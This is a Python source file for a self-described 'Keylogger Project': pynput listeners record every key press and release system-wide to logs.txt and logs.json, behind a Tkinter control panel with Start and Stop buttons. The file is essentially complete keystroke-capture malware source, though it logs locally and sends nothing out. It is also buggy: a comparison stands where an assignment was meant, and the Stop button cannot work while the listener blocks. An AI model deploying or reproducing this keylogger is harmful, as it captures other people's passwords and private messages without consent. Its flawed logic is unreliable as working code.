import tkinter as tk
from tkinter import font
from pynput import keyboard
import json

key_list=[]
x=False
key_strokes=""

def update_txt_file(key):
    with open('logs.txt', 'w+') as key_stroke:
        key_stroke.write(key)

def update_json_file(key_list):
    with open('logs.json', '+wb') as key_log:
        key_list_bytes = json.dumps(key_list).encode()
        key_log.write(key_list_bytes)

def on_press(key):
    global x, key_list
    if x == False:
        key_list.append(
            {'Pressed': f'{key}'}
        )
        x == True
    if x == True:
        key_list.append(
            {'Held': f'{key}'}
        )
    update_json_file(key_list)

def on_release(key):
    global x, key_list, key_strokes
    key_list.append(
        {'Release': f'{key}'}
    )
    if x == True:
        x = False
    update_json_file(key_list)

    key_strokes=key_strokes+str(key)
    update_txt_file(str(key_strokes))

def butaction():
    print("[+] Running Keylogger Successfully! \n[!] Saving the key logs in 'logs.json'")
    # Note: This block will freeze the GUI once activated
    with keyboard.Listener(
        on_press=on_press,
        on_release=on_release) as Listener:
        Listener.join()

def stopaction():
    # This function is attached to the Stop button, 
    # but it won't trigger while Listener.join() is running.
    print("[!] Attempting to stop...")


root = tk.Tk()
root.geometry("350x350")
root.title("Keylogger Control Panel")
root.configure(bg="#1E1E2E") 


# --- Fonts ---
title_font = font.Font(family="Helvetica", size=16, weight="bold")
btn_font = font.Font(family="Helvetica", size=12, weight="bold")

# --- UI Elements ---
lbl_title = tk.Label(root, text="Keylogger Project", font=title_font, bg="#1E1E2E", fg="#CBA6F7")
lbl_title.pack(pady=(40, 30))

# Start Button (Linked to original butaction)
btn_start = tk.Button(root, text="▶ Start Keylogger", font=btn_font, bg="#A6E3A1", fg="#11111B",
                      activebackground="#89DCEB", borderwidth=0, padx=20, pady=10, width=15, 
                      cursor="hand2", command=butaction)
btn_start.pack(pady=10)

# Stop Button 
btn_stop = tk.Button(root, text="■ Stop Keylogger", font=btn_font, bg="#F38BA8", fg="#11111B",
                     activebackground="#F9E2AF", borderwidth=0, padx=20, pady=10, width=15,
                     cursor="hand2", command=stopaction)
btn_stop.pack(pady=10)



root.mainloop()
